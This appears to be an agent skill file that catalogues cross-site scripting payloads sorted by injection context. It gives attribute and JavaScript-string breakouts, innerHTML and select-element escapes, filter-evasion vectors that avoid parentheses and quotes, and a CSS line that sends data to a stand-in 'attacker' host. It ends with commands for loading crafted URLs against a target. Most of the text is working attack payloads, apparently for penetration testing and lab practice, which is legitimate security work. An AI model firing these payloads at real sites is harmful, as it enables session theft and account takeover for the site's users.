---
name: xss-context-payloads
description: "Choose and build context-specific XSS payloads for HTML bodies, attributes, URL attributes, JavaScript strings and template literals, select/option elements, SVG/MathML, event-handler-only restrictions, and limited-character filters. Use after a reflection or sink is found and a working payload is needed."
---

# XSS context payloads

The context decides the payload. First find where the input lands in the live DOM
(not just the raw response), then pick the smallest payload that breaks out or
triggers execution, and repair the surrounding syntax so the page still parses.

Related skills: `xss-finding`, `xss-filter-evasion`,
`client-side-template-injection`, `csp-bypass`, `xss-exploitation`.

Use `alert(document.domain)` for proof. In cross-origin iframes use `print()`.
On constrained/practice targets, a DOM mutation can verify execution without a
dialog: `onerror=document.body.dataset.x=1`.

## Quick context table

| Context | Payload |
|---|---|
| HTML text | `<script>alert(document.domain)</script>` or `<img src=x onerror=alert(document.domain)>` |
| HTML attribute, quotes available | `" autofocus onfocus=alert(document.domain) x="` |
| HTML attribute, angle brackets only blocked | `" autofocus onfocus=alert(document.domain) x="` |
| HTML attribute, angle brackets and quotes encoded | try `autofocus onfocus=...` if attribute is unquoted; otherwise find another injection point |
| Unquoted attribute | ` autofocus onfocus=alert(document.domain) ` |
| `href`/`src`/`action` URL attribute | `javascript:alert(document.domain)` (needs click for anchors; iframes/frames may run immediately) |
| `<select>` / `<option>` context | `</select><img src=x onerror=alert(document.domain)>` |
| `document.write` inside `<select>` | `</select><img src=x onerror=alert(document.domain)>` or `</option></select>...` |
| JS single-quoted string | `';alert(document.domain)//` or `'-alert(document.domain)-'` |
| JS string with `'` escaped by backslash | `\';alert(document.domain)//` |
| JS string with angle brackets HTML-encoded | use the JS breakout above; if in an event attribute, use HTML entities for quotes (`&apos;`, `&#x27;`) |
| JS template literal | `${alert(document.domain)}` (no need to close the literal) |
| Inside a `<script>` block, can close tag | `</script><img src=x onerror=alert(document.domain)>` |
| Event handler with JS string and HTML-encoded quotes | `&apos;-alert(document.domain)-&apos;` |
| AngularJS expression / `ng-app` | `{{constructor.constructor('alert(document.domain)')()}}` (see `client-side-template-injection`) |
| `innerHTML` sink | `<img src=x onerror=alert(document.domain)>` (script tags inserted via `innerHTML` do not execute; Academy notes `svg onload` may not fire via `innerHTML`, so prefer `img`/`iframe`) |
| `innerHTML` sink with `=` blocked | Safari 27.2 / older behavior: HTML payload `<select><selectedcontent></selectedcontent><option><svg><script>alert(1)</script>` (if placed inside a JS template string, write the closing tag as `<\/script>`; Chrome 153+ patched; test target browser) |
| CSS `style` attribute/context | `background-image:url(https://attacker/?x=...)`; avoid untrusted CSS (see `css-injection`) |
| SVG context | `<svg onload=alert(document.domain)>`, `<svg><script>alert(document.domain)</script>`, `<foreignObject><img src=x onerror=...>` |
| MathML context | `<math><mtext><img src=x onerror=...>` / SVG inside MathML; test browser parser |

## Breaking down the main cases

### HTML body / tag injection

Classic vectors:

```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<iframe srcdoc="<script>alert(document.domain)</script>">
<svg onload=alert(document.domain)>
<details open ontoggle=alert(document.domain)>
<video><source onerror=alert(document.domain)>
```

Prefer event handlers when the injection lands in a sanitizer that strips
`<script>` or when `innerHTML` ignores script tags.

### HTML attributes

If you can terminate the quoted attribute value, add a new attribute:

```html
" autofocus onfocus=alert(document.domain) x="
```

- `autofocus` triggers `onfocus` without user interaction on focusable elements.
- Every HTML element can be made focusable with `tabindex=1`; many elements
  support `autofocus`.
- If `autofocus` is filtered, use `onmouseover`, `onclick`, `accesskey`, or a
  popover/`onbeforetoggle` vector that requires a click.
- If angle brackets are blocked but quotes are allowed, attribute injection
  still works; if quotes are blocked, look for unquoted attributes or a
  JavaScript/URL context.

HTML-encoding trick in event handlers: the browser HTML-decodes attribute values
before JavaScript executes, so an application that blocks `'` may still accept
`&apos;`:

```html
onclick="x='&apos;-alert(document.domain)-&apos;'"
```

### URL attributes

If input lands in `href`, `src`, `action`, `formaction`, or `data` and you can
control the scheme:

```html
javascript:alert(document.domain)
```

`javascript:` URLs may require a click in links. If the tag runs immediately
(`iframe src`, `frame src`, `object data`), it can execute on load. Validate how
the page prefixes/encodes the URL; `data:text/html,<script>...` is another
option when `data:` is allowed.

### `<select>` / `<option>` and `document.write`

A `<select>` only permits option/optgroup content while open. Close it first:

```html
</select><img src=x onerror=alert(document.domain)>
```

If the injection is inside an `<option>`, close both:

```html
</option></select><img src=x onerror=alert(document.domain)>
```

The same principle applies to `<textarea>`, `<title>`, `<xmp>`, and `<style>`,
which treat their contents as raw text: close the raw-text element first.

### JavaScript string contexts

Single-quoted string:

```js
';alert(document.domain)//
```

or:

```js
'-alert(document.domain)-'
```

If the app escapes `'` with a backslash but does not escape backslashes, send a
backslash before the quote so the app's backslash is neutralized:

```js
\';alert(document.domain)//
```

Template literal: expressions inside `${...}` are evaluated even without
breaking out:

```js
${alert(document.domain)}
```

If you are inside a `<script>` block and can break out with `</script>`, the
HTML parser will start a new element before JS parsing; an unterminated earlier
string does not stop the later block:

```html
</script><img src=x onerror=alert(document.domain)>
```

### Character-constrained contexts

When parentheses are blocked, use a call without parentheses. Common patterns:

```js
onerror=alert;throw 1
throw onerror=alert,1
```

Research-grade minimal vectors (Gareth Heyes / PortSwigger Research):

```html
<svg/onload=Event.prototype.toString=onload;onpageshow=alert;return+1>
```

```html
<svg/onload=return{}.__proto__.toString=onload,onpageshow=alert,1>
```

These avoid spaces, quotes, parentheses, square brackets, backticks, and arrow
functions; verify they still work in the target browser and context.

For HTML tag-name abuse where attribute JavaScript is filtered (2026 research):

```html
<alert(1) onfocus="attributes[0].value=localName,new onfocus" autofocus tabindex=1>
```

`localName` exposes the lowercased tag name as executable JS; variants use
`getAttributeNode('onfocus').value`, `attributes[0].textContent`,
`attributes[0].nodeValue`, `part`, `classList`, `contenteditable`,
`setHTMLUnsafe`, or `innerHTML=localName+attributes[0].value`. See
`xss-filter-evasion`.

### Event handler choice

Automatic (no user interaction) when possible:

- `onerror` on broken `img`, `video`, `source`, `script`, `link`
- `onload` on `svg`, `body`, `iframe`, `img`, `video`
- `onfocus` + `autofocus` / `tabindex=1`
- `ontoggle` + `open` on `<details>`
- animation events (`onbegin`, `onend`, `onrepeat`) on SVG animation elements
- `oncontentvisibilityautostatechange` with `style="content-visibility:auto"`

User interaction:

- `onclick`, `onmouseover`, `onpointerover`
- `onbeforetoggle`/`ontoggle` with `popover` + `popovertarget` (also works in
  hidden inputs/meta tags if an existing popover or duplicate id exists)
- `accesskey` + key press
- `onpointercancel`, `onwebkitmouseforce*`,
  `onwebkitplaybacktargetavailabilitychanged` (browser/user dependent)

## Encoding rules

- **HTML context**: encode `& < > " '`
- **JavaScript string context**: Unicode-escape `< > " ' & \n \r` (and U+2028/U+2029)
- **Event handler attributes**: encode for JS first, then HTML-encode the result
  (two layers)
- **URL query/hash**: URL-encode the payload exactly once; if the application
  decodes once and then outputs to HTML, craft accordingly
- **JSON response**: use a JSON serializer and correct `Content-Type`; do not
  inject raw HTML into JSON unless that JSON is rendered into HTML

## Repair the surrounding markup

Always close/balance the markup after your payload so subsequent JS still runs:

- Close the string (`//` comments out the rest of the line, or `/* ... */`).
- Close tags/quotes you broke out of, and add dummy attributes if needed.
- If an existing script is left with a syntax error, it stops executing; a
  later script block may still execute because HTML parsing happens first.

## Verify

Open the crafted URL with `bctl`, check the rendered DOM and console, and
confirm the lab status or impact:

```bash
bctl --session steel open 'https://target.example/?x=<encoded>'
bctl --session steel eval 'document.body.innerText'
bctl --session steel console --clear
```
